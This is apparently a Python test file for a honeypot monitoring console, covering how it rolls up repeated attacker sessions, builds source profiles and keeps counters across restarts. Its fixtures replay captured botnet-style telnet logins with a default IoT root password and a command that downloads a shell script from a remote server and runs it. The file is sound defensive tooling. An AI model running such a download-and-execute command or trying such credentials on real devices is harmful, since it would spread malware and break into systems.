"""Repeated sessions and logins are rolled up in the history; everything else sees them all."""

import base64
import json
import re
import time
from pathlib import Path

from test_console_v2 import make_web, rec
from test_protocols import iscsi, tns

import flensburg.console
from flensburg.console.config import HistoryConfig, MemoryConfig
from flensburg.console.correlate import Correlator, first_byte_wait
from flensburg.console.memory import LongMemory
from flensburg.console.repeats import Repeats
from flensburg.console.store import Store

IP = "192.0.2.10"
REAL_GMTIME = time.gmtime


def session(seq, password="xc3511", server="45.95.147.10", marker="ECCHI", ip=IP):
    r = rec(seq, ip=ip, port=23, kind="session")
    r["src_port"] = 30000 + seq
    r["detail"] = {"handler": "shell", "protocol": "telnet", "logged_in": True,
                   "logins": [["root", password]], "accepted": ["root", password],
                   "commands": ["enable", f"/bin/busybox {marker}",
                                f"cd /tmp; wget http://{server}/bins.sh; sh bins.sh"]}
    return r


def vnc(seq, response):
    r = rec(seq, ip=IP, port=5900, kind="decoy")
    r["src_port"] = 30000 + seq
    r["detail"] = {"handler": "opencanary", "module": "vnc", "logtype": 12001,
                   "logdata": {"VNC Server Challenge": f"{seq:032x}",
                               "VNC Client Response": response,
                               "VNC Password": "<Password was not in the common list>"}}
    return r


def console(tmp_path, keep=3):
    hub, _ = make_web(tmp_path)
    hub.store.cfg = HistoryConfig(repeat_keep=keep)
    hub.repeats = Repeats(keep)
    hub.correlator = Correlator(86400)
    return hub


def stored(hub):
    hub.store.flush()
    return [json.loads(x) for x in hub.store.records_of(IP)]


def one_hour(monkeypatch):
    """Freeze the clock in the middle of an hour, so a test never straddles two."""
    now = time.time() // 3600 * 3600 + 600
    monkeypatch.setattr(time, "time", lambda: now)
    gm = time.gmtime(now)
    monkeypatch.setattr(time, "gmtime", lambda *a: gm)


def test_sessions_are_rolled_up(tmp_path, monkeypatch):
    one_hour(monkeypatch)
    hub = console(tmp_path)
    for i in range(1, 11):
        hub.publish("vps", session(i, password=["xc3511", "admin"][i % 2], marker=f"MARK{i}"))
    rows = stored(hub)
    assert len(rows) == 4 and len([x for x in hub.buffer]) == 10
    rl = rows[-1]["rl"]
    assert rl["n"] == 7 and "×7" in rows[-1]["x"]
    assert sorted(c[2:] for c in rl["cr"]) == [["admin", 3], ["xc3511", 4]]
    assert sorted(rl["acc"]) == [["root", "admin", 3], ["root", "xc3511", 4]]
    assert hub.store.counts_by_ip(0)[IP] == 10


def test_a_new_server_is_kept(tmp_path, monkeypatch):
    one_hour(monkeypatch)
    hub = console(tmp_path, keep=1)
    for i in range(1, 6):
        hub.publish("vps", session(i))
    hub.publish("vps", session(6, server="45.95.147.11"))
    rows = stored(hub)
    assert "rl" not in rows[-1] and "45.95.147.11" in rows[-1]["d"]["commands"][-1]


def test_counters_survive_a_restart(tmp_path, monkeypatch):
    one_hour(monkeypatch)
    hub = console(tmp_path)
    for i in range(1, 11):
        hub.publish("vps", session(i, password=["xc3511", "admin"][i % 2]))
    for i in range(11, 21):
        hub.publish("vps", vnc(i, f"{i:032x}"))
    before = hub.correlator.profile(IP)
    today = dict(hub.today)
    hub.store.flush()
    hub.store.close()
    again = console(tmp_path)
    again.restore()
    after = again.correlator.profile(IP)
    for key in ("n", "kinds", "connections", "services", "logins", "accepted", "credentials",
                "rhythm"):
        assert after[key] == before[key], key
    hits = {p["id"]: p.get("n") for p in before["patterns"]}
    assert {p["id"]: p.get("n") for p in after["patterns"]} == hits
    assert again.correlator.sources[IP].blind_creds == hub.correlator.sources[IP].blind_creds
    assert again.today == today
    # The same row goes on after the restart.
    again.publish("vps", session(30, password="admin"))
    rolled = [e for e in stored(again) if e.get("rl") and e["k"] == "session"]
    assert len(rolled) == 1 and rolled[0]["rl"]["n"] == 8


def test_rhythm_survives_the_rolled_rows(tmp_path, monkeypatch):
    # The row keeps the times of the last visits only: the first must not look like a pause.
    one_hour(monkeypatch)
    start = time.time() - 550
    hub = console(tmp_path)
    for i in range(1, 101):
        r = vnc(i, f"{i:032x}")
        r["ts"] = time.strftime("%Y-%m-%dT%H:%M:%S.000Z", REAL_GMTIME(start + i * 5))
        hub.publish("vps", r)
    hub.store.flush()
    hub.store.close()
    again = console(tmp_path)
    again.restore()
    before, after = (h.correlator.profile(IP)["rhythm"] for h in (hub, again))
    assert before == after and after["spread"] == 0 and after["median_s"] == 5


def test_vnc_pairs_are_kept_for_later(tmp_path, monkeypatch):
    one_hour(monkeypatch)
    hub = console(tmp_path, keep=1)
    for i in range(1, 6):
        hub.publish("vps", vnc(i, f"{i:032x}"))
    row = stored(hub)[-1]
    assert row["rl"]["n"] == 4 and len(row["rl"]["vnc"]) == 4


def test_zero_keeps_everything(tmp_path):
    hub = console(tmp_path, keep=0)
    for i in range(1, 11):
        hub.publish("vps", session(i))
    assert len(stored(hub)) == 10


def test_old_database_gets_the_new_column(tmp_path):
    import sqlite3
    db = sqlite3.connect(tmp_path / "console.db")
    db.execute("CREATE TABLE events (id INTEGER PRIMARY KEY, ts REAL NOT NULL, "
               "line TEXT NOT NULL, ip TEXT)")
    db.execute("INSERT INTO events VALUES (1, 5.0, '{}', '192.0.2.1')")
    db.commit()
    db.close()
    assert Store(HistoryConfig(), tmp_path).counts_by_ip(0) == {"192.0.2.1": 1}


# -- what an unknown payload is, and what a source is called ------------------------------------

def payload(seq, data, port, **detail):
    r = rec(seq, ip=IP, port=port, kind="payload")
    r["detail"] = {"protocol": "unknown", "data_b64": base64.b64encode(data).decode(), **detail}
    return r


def test_older_antennas_payloads_are_read_again(tmp_path):
    hub = console(tmp_path)
    hub.publish("vps", payload(1, iscsi(b"InitiatorName=iqn.x:1\x00"), 3260, first_byte_ms=6010))
    e = json.loads(hub.buffer[-1])
    assert e["d"]["protocol"] == "iscsi" and e["x"].startswith("iscsi")
    assert e["ci"] == [["iscsi", "initiator iqn.x:1"]] and "mm" not in e
    hub.publish("vps", payload(2, tns(b"(CONNECT_DATA=(CID=(PROGRAM=p)))"), 80))
    assert "wrong-port-tns" in json.loads(hub.buffer[-1])["ex"]
    hub.publish("vps", payload(3, b"\xde\xad\xbe\xef", 9999))
    p = hub.correlator.profile(IP)
    assert p["services"] == {"iscsi": 1, "tns": 1, "unknown": 1}
    assert p["first_byte"] == {"median_s": 6.0, "n": 1, "steady": False}


def test_first_byte_wait():
    assert first_byte_wait([]) is None
    assert first_byte_wait([6.0, 6.1, 5.9, 6.0])["steady"]
    assert not first_byte_wait([0.1, 6.0, 12.0, 3.0])["steady"]


def test_declared_scanner_gets_no_ioc_score(tmp_path):
    hub = console(tmp_path)

    class Research:
        def match(self, ip):
            return "driftnet"

    hub.ioc.lookup = lambda ip: (["ipsum"], 3)
    hub.publish("vps", rec(1, ip=IP))
    assert json.loads(hub.buffer[-1])["sc"] == 3
    hub.research = Research()
    hub.publish("vps", rec(2, ip=IP))
    e = json.loads(hub.buffer[-1])
    assert "sc" not in e and e["sl"] == 3 and e["i"] == ["ipsum"]
    hub.publish("vps", session(3))  # it broke in: then the lists count
    assert json.loads(hub.buffer[-1])["sc"] == 3


def test_published_records_reach_every_trend(tmp_path):
    hub = console(tmp_path)
    hub.memory = LongMemory(MemoryConfig(), tmp_path)
    hub.publish("vps", session(1))
    hub.memory.flush()
    keys = set(hub.memory.trend_series(time.time() - 86400, time.time())["records"])
    assert "cat:shell" in keys and any(k.startswith("lvl:") for k in keys)


def test_no_function_is_declared_twice():
    # In one scope the last declaration silently wins: a second loadTrends() had left the
    # Trends tab empty.
    js = (Path(flensburg.console.__file__).parent / "static/app.js").read_text()
    names = re.findall(r"^  (?:async )?function (\w+)", js, re.M)
    assert len(names) == len(set(names))


def test_syns_are_rolled_up_and_come_back(tmp_path, monkeypatch):
    one_hour(monkeypatch)
    hub = console(tmp_path)
    for i in range(1, 101):
        r = rec(i, ip=IP, port=5900)
        r["src_port"] = 40000 + i
        r["detail"] = {"ttl": 50, "window": 64240, "tcp_options": "M1440,S,T,N,W7"}
        hub.publish("vps", r)
    hub.publish("vps", rec(200, ip=IP, port=22))  # another port: another count
    rows = stored(hub)
    assert len(rows) == 5 and sum(r.get("rl", {}).get("n", 1) for r in rows) == 101
    before = hub.correlator.profile(IP)
    ports = list(hub.correlator.sources[IP].sports_kernel)
    hub.store.close()
    again = console(tmp_path)
    again.restore()
    after = again.correlator.profile(IP)
    for key in ("n", "kinds", "connections", "ports", "services", "hops", "source_ports_kernel"):
        assert after[key] == before[key], key
    assert list(again.correlator.sources[IP].sports_kernel)[-60:] == ports[-60:]
    assert {p["id"]: p.get("n") for p in after["patterns"]} == {
        p["id"]: p.get("n") for p in before["patterns"]}


def test_connections_that_sent_nothing(tmp_path):
    hub = console(tmp_path)
    r = rec(1, ip=IP, port=80, kind="connect")
    r["detail"] = {"handler": "listener"}
    hub.publish("vps", r)
    p = hub.correlator.profile(IP)
    assert (p["connections"], p["services"], p["silent"]) == (1, {}, 1)
